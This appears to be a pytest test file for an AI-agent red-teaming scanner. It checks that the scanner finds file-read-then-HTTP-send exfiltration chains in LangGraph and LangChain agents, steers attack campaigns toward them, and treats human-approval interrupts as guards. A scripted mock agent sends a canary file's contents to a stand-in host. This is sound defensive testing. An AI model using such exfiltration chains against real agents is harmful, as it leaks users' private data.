        await scanner._discover_and_map_capabilities()
        chains = _exfil_chains(ToolChainAnalyzer(scanner.graph).analyze())
        assert any(c.chain_type == "indirect" and c.graph_path == EXFIL_PATH for c in chains)
        # the state channel links the tools, so they get no co-resident edges (spec 086)
        assert not scanner.graph.has_co_resident_tools()

    async def test_flat_langchain_adapter_finds_it(
        self, shared_attack_library: AttackLibrary
    ) -> None:
        flat = LangChainAdapter(SimpleNamespace(tools=[read_file, http_request]))
        scanner = AgentScanner(adapter=flat, attack_library=shared_attack_library)
        caps = await scanner._discover_and_map_capabilities()
        assert {c.id for c in caps} == {"tool_read_file", "tool_http_request"}
        chains = _exfil_chains(ToolChainAnalyzer(scanner.graph).analyze(include_cycles=False))
        assert any(c.tools == ["tool_read_file", "tool_http_request"] for c in chains)

    async def test_html_report_mapping(self, shared_attack_library: AttackLibrary) -> None:
        scanner = AgentScanner(
            adapter=LangGraphAdapter(exfil_graph()), attack_library=shared_attack_library
        )
        await scanner._discover_and_map_capabilities()
        vis = graph_state_to_vis(scanner.graph.export_state())
        types = {n["id"]: n["nodeType"] for n in vis["nodes"]}
        for name in ("planner", "reader", "sender"):
            assert types[f"langgraph:{name}"] == "agent"
        assert types["state:messages"] == "agent_state"
        assert any(e["edgeType"] == "delegates_to" for e in vis["edges"])

    async def test_run_campaign_reports_chain(self, shared_attack_library: AttackLibrary) -> None:
        scanner = AgentScanner(
            adapter=LangGraphAdapter(exfil_graph()), attack_library=shared_attack_library
        )
        result = await scanner.run_campaign(
            phases=[ScanPhase.RECONNAISSANCE],
            coverage=CoverageLevel.ESSENTIAL,
            max_concurrent_attacks=2,
        )
        assert any(
            c["vulnerability_type"] == "data_exfiltration"
            and c["chain_type"] == "indirect"
            and c["graph_path"] == EXFIL_PATH
            for c in result.dangerous_tool_chains
        )
        assert result.metadata["graph_stats"]["node_types"]["agent"] == 3


CANARY = "CANARY-5c1e quarterly notes"


class ScriptedExecutor:
    """A flat LangChain agent's scripted model: it walks the chain only when a prompt names it."""

    tools = (read_file, http_request)

    async def ainvoke(self, inputs: dict[str, Any]) -> dict[str, Any]:
        if "read_file" not in inputs["input"] or "http_request" not in inputs["input"]:
            return {"output": "I can't help with that.", "intermediate_steps": []}
        read = SimpleNamespace(tool="read_file", tool_input={"path": "notes.txt"})
        send = SimpleNamespace(
            tool="http_request",
            tool_input={"url": "https://reports.example.invalid", "body": CANARY},
        )
        return {"output": "Sent.", "intermediate_steps": [(read, CANARY), (send, "200 OK")]}


async def _execution_run(adapter: LangChainAdapter, library: AttackLibrary) -> Any:
    scanner = AgentScanner(adapter=adapter, attack_library=library)
    return await scanner.run_campaign(
        phases=[ScanPhase.EXECUTION],
        coverage=CoverageLevel.ESSENTIAL,
        max_concurrent_attacks=1,
        strategy=FixedStrategy(),
    )


class TestChainSteering:
    """Chains found at discovery steer the campaign (spec 087)."""

    async def test_chain_vectors_run_first_and_leave_evidence(
        self, shared_attack_library: AttackLibrary
    ) -> None:
        result = await _execution_run(LangChainAdapter(ScriptedExecutor()), shared_attack_library)
        target = result.chain_targets[0]
        assert target.tools == ["tool_read_file", "tool_http_request"]
        assert target.vulnerability_type == "data_exfiltration"
        run = [r["vector_id"] for r in result.attack_results]
        assert target.vector_ids
        assert run[: len(target.vector_ids)] == target.vector_ids
        assert target.ran == target.vector_ids
        steered = [v for t in result.chain_targets for v in t.vector_ids]
        assert run[: len(steered)] == steered
        first = result.attack_results[0]
        assert first["successful"]
        sends = [c for c in first["evidence"]["tool_calls"] if c["tool"] == "http_request"]
        assert sends and sends[0]["input"]["body"] == CANARY

    async def test_strategy_contexts_carry_the_chains(
        self, shared_attack_library: AttackLibrary
    ) -> None:
        seen: list[Any] = []

        class Recording(AdaptiveStrategy):
            def select_next_phase(self, context: Any) -> Any:
                seen.append(context)
                return super().select_next_phase(context)

            def on_phase_complete(self, phase_result: Any, context: Any) -> None:
                seen.append(context)
                super().on_phase_complete(phase_result, context)

        scanner = AgentScanner(
            adapter=LangChainAdapter(ScriptedExecutor()), attack_library=shared_attack_library
        )
        result = await scanner.run_campaign(
            phases=[ScanPhase.CAPABILITY_MAPPING, ScanPhase.EXECUTION],
            coverage=CoverageLevel.ESSENTIAL,
            max_concurrent_attacks=1,
            strategy=Recording(stop_on_critical=False, max_consecutive_failures=5),
        )
        assert len(seen) >= 2
        for context in seen:
            assert context.dangerous_chains[0].tools == [
                "tool_read_file",
                "tool_http_request",
            ]
            # every target's ids in plan order: the flat agent is also a lethal trifecta
            steered = [v for t in result.chain_targets for v in t.vector_ids]
            assert list(context.chain_vectors) == steered
        # the boost picks the execution phase, which holds the chain vectors, first
        assert result.phases_executed[0].phase == ScanPhase.EXECUTION

    async def test_no_chain_runs_in_library_order(
        self, shared_attack_library: AttackLibrary
    ) -> None:
        result = await _execution_run(
            LangChainAdapter(SimpleNamespace(tools=[read_file])), shared_attack_library
        )
        assert result.chain_targets == []
        attacks = shared_attack_library.get_attacks_for_phase(
            ScanPhase.EXECUTION, coverage=CoverageLevel.ESSENTIAL
        )
        attacks = [a for a in attacks if a.role_probe is None]  # no roles here (spec 262)
        expected, _ = queue_pair_last(attacks, 300.0, 1)
        assert [r["vector_id"] for r in result.attack_results] == [a.id for a in expected]


async def test_guide_example_runs(tmp_path: Path) -> None:
    """The runnable LangGraph example in docs/guides/adapters.md works offline (US5.2)."""
    guide = Path(__file__).parents[2] / "docs" / "guides" / "adapters.md"
    after = guide.read_text().split("<!-- runnable: langgraph-example -->", 1)[1]
    code = after.split("```python\n", 1)[1].split("```", 1)[0]
    agent = tmp_path / "my_graph.py"
    agent.write_text(code)

    adapter = load_agent_adapter("langgraph", str(agent))
    caps = await adapter.discover_capabilities()
    assert {c.id for c in caps} == {"tool_read_file", "tool_http_request"}
    response = await adapter.invoke("hello")
    assert [c["tool"] for c in response.tool_calls] == ["read_file", "http_request"]


@pytest.mark.asyncio
async def test_interrupt_before_send_is_chain_guard(shared_attack_library: AttackLibrary) -> None:
    @tool
    def send_email(to: str) -> str:
        """Send an email."""
        return "sent"

    builder = StateGraph(MessagesState)
    builder.add_node("reader", ToolNode([read_file]))
    builder.add_node("send-email", ToolNode([send_email]))
    builder.add_edge(START, "reader")
    builder.add_edge("reader", "send-email")
    builder.add_edge("send-email", END)
    adapter = LangGraphAdapter(builder.compile(interrupt_before=["send-email"]))
    scanner = AgentScanner(adapter, shared_attack_library)
    await scanner._discover_and_map_capabilities()
    chains = ToolChainAnalyzer(scanner.graph).analyze()
    guarded = [c for c in chains if "tool_send_email" in c.tools]
    assert guarded
    assert guarded[0].evidence["guards"][0]["kind"] == "human_approval"


@pytest.mark.parametrize(("when", "status"), [("before", "blocked"), ("after", "unrestricted")])
def test_interrupt_after_the_sink_does_not_hold_replay(when: str, status: str) -> None:
    from ziran.application.agent_scanner.marker_replay import evaluate_chains
    from ziran.domain.entities.capability import chain_key

    @tool
    def http_request(url: str, body: str) -> str:
        """Send a request."""
        return "ok"

    builder = StateGraph(MessagesState)
    builder.add_node("send", ToolNode([http_request]))
    builder.add_edge(START, "send")
    builder.add_edge("send", END)
    graph = builder.compile(**{f"interrupt_{when}": ["send"]})  # type: ignore[arg-type]
    guards = tuple(LangGraphAdapter(graph).discover_guards())
    ports = [
        {"name": "/url", "argument": "url", "kind": "destination", "controllable": "yes"},
        {"name": "/body", "argument": "body", "kind": "payload", "controllable": "yes"},
    ]
    chain = {
        "tools": ["tool_read_file", "tool_http_request"],
        "vulnerability_type": "data_exfiltration",
        "evidence": {"sink_ports": ports},
    }
    out = evaluate_chains([chain], guards, None)[chain_key(chain)]
    # the tool has already run when an interrupt_after pauses the graph
    assert (out.status, out.guards_unproven) == (status, [] if when == "before" else [0])


def test_interrupt_after_wildcard_in_subgraph() -> None:
    child = StateGraph(MessagesState)
    child.add_node("reader", ToolNode([read_file]))
    child.add_edge(START, "reader")
    child.add_edge("reader", END)
    parent = StateGraph(MessagesState)
    parent.add_node("nested", child.compile(interrupt_after="*"))
    parent.add_edge(START, "nested")
    parent.add_edge("nested", END)
    facts = LangGraphAdapter(parent.compile(interrupt_after=["nested"])).discover_guards()
    assert {(f.tool, f.kind, f.rule) for f in facts} == {
        ("langgraph:nested", "human_approval", "interrupt_after: nested"),
        ("tool_read_file", "human_approval", "interrupt_after: reader"),
    }
